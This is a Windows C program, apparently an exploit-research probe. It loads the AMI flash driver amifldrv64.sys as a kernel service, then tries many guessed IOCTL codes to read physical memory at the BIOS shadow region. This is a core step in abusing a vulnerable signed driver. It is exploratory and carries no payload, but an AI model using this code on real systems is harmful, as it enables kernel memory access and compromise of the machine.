#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#pragma comment(lib, "advapi32.lib")

/* amifldrv64 IOCTLs from CVE analysis:
 * Device: \\.\genericdrv
 * IOCTL for physical memory map: 0x222808 or 0x222808
 * Buffer: { PhysAddr:8, Size:4 } -> returns mapped VA
 * 
 * Or it might use ZwMapViewOfSection on \Device\PhysicalMemory
 * which is the classic AMI flash approach.
 */

int main() {
    /* Load the driver */
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    wchar_t path[MAX_PATH];
    GetModuleFileNameW(NULL, path, MAX_PATH);
    wchar_t* s = wcsrchr(path, L'\\'); if (s) *(s+1)=0;
    wcscat_s(path, L"amifldrv64.sys");
    SC_HANDLE svc = CreateServiceW(scm, L"AmiTest", L"AmiTest", SERVICE_ALL_ACCESS,
        SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE, path, NULL,NULL,NULL,NULL,NULL);
    if (!svc) svc = OpenServiceW(scm, L"AmiTest", SERVICE_ALL_ACCESS);
    if (svc) { StartServiceW(svc, 0, NULL); CloseServiceHandle(svc); }
    CloseServiceHandle(scm);
    Sleep(500);

    /* Try to open the device */
    HANDLE h = CreateFileA("\\\\.\\genericdrv", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    printf("Device \\\\.\\\\.\\genericdrv: %p (err=%lu)\n", h, GetLastError());
    
    if (h == INVALID_HANDLE_VALUE) {
        /* Try alternate names */
        const char* names[] = { "\\\\.\\AmiFlash", "\\\\.\\AMI", "\\\\.\\Amifldrv64", "\\\\.\\PhysicalMemory" };
        for (int i = 0; i < 4; i++) {
            h = CreateFileA(names[i], GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
            if (h != INVALID_HANDLE_VALUE) {
                printf("Found device: %s (handle=%p)\n", names[i], h);
                break;
            }
        }
    }
    
    if (h == INVALID_HANDLE_VALUE) {
        printf("No device found\n");
        goto cleanup;
    }

    printf("\n=== Testing AMI IOCTLs ===\n");
    /* Try known AMI flash IOCTLs for physical memory access */
    uint32_t ioctls[] = {
        0x222000, 0x222004, 0x222008, 0x22200C, 0x222010,
        0x222400, 0x222404, 0x222408, 0x22240C, 0x222410,
        0x222800, 0x222804, 0x222808, 0x22280C, 0x222810,
        0x222C00, 0x222C04, 0x222C08,
        0x9C402004, 0x9C402008, 0x9C40200C, 0x9C402010,
        0x9C406000, 0x9C406004,
    };
    
    for (int c = 0; c < sizeof(ioctls)/sizeof(ioctls[0]); c++) {
        /* Try with a simple 16-byte buffer: [addr64:8][size:4][pad:4] */
        uint8_t buf[32] = {0};
        *(uint64_t*)(buf + 0) = 0xFE000;  /* BIOS shadow */
        *(uint32_t*)(buf + 8) = 0x1000;   /* 4KB */
        DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, ioctls[c], buf, 16, buf, 32, &ret, NULL);
        if (ok) {
            printf("IOCTL 0x%08X: OK! ret=%lu\n", ioctls[c], ret);
            for (int j = 0; j < (int)(ret < 32 ? ret : 32); j += 4)
                printf("  [%02X] 0x%08X\n", j, *(uint32_t*)(buf + j));
        }
        DWORD err = GetLastError();
        if (!ok && err != 1 && err != 87 && err != 6)
            printf("IOCTL 0x%08X: err=%lu\n", ioctls[c], err);
    }

    CloseHandle(h);
cleanup:
    scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    svc = OpenServiceW(scm, L"AmiTest", SERVICE_STOP|DELETE);
    if (svc) { SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss); DeleteService(svc); CloseServiceHandle(svc); }
    CloseServiceHandle(scm);
    return 0;
}
